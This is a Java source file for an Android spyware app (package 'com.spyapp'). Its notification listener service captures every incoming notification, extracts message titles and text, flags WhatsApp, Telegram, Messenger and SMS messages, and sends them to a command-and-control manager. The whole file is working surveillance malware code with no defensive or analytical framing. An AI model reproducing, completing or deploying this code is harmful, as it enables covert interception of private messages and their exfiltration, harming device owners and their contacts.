package com.spyapp.notification;

import android.os.Bundle;
import android.service.notification.StatusBarNotification;
import android.util.Log;
import com.spyapp.crypto.C2Manager;
import org.json.JSONObject;

/**
 * Notification Listener Service
 * Intercepts all incoming notifications and message previews
 */
public class NotificationListenerService extends android.service.notification.NotificationListenerService {
    
    private static final String TAG = "NotificationListener";
    private C2Manager c2Manager;
    
    @Override
    public void onCreate() {
        super.onCreate();
        c2Manager = new C2Manager(this);
        Log.d(TAG, "Notification listener service started");
    }
    
    @Override
    public void onNotificationPosted(StatusBarNotification sbn) {
        try {
            String packageName = sbn.getPackageName();
            Bundle extras = sbn.getNotification().extras;
            
            JSONObject json = new JSONObject();
            json.put("package", packageName);
            json.put("post_time", sbn.getPostTime());
            json.put("id", sbn.getId());
            json.put("tag", sbn.getTag());
            
            // Extract notification content
            if (extras != null) {
                String title = extras.getString("android.title");
                String text = extras.getCharSequence("android.text") != null ?
                             extras.getCharSequence("android.text").toString() : "";
                String bigText = extras.getCharSequence("android.bigText") != null ?
                                extras.getCharSequence("android.bigText").toString() : "";
                
                json.put("title", title);
                json.put("text", text);
                json.put("big_text", bigText);
            }
            
            // Check if it's a messaging notification
            boolean isMessaging = packageName.contains("whatsapp") ||
                                 packageName.contains("telegram") ||
                                 packageName.contains("messenger") ||
                                 packageName.contains("sms");
            
            json.put("is_messaging", isMessaging);
            
            c2Manager.sendTelemetry("notification", json);
            Log.d(TAG, "Notification intercepted: " + packageName);
            
        } catch (Exception e) {
            Log.e(TAG, "Failed to process notification", e);
        }
    }
    
    @Override
    public void onNotificationRemoved(StatusBarNotification sbn) {
        // Optional: log notification dismissal
    }
}
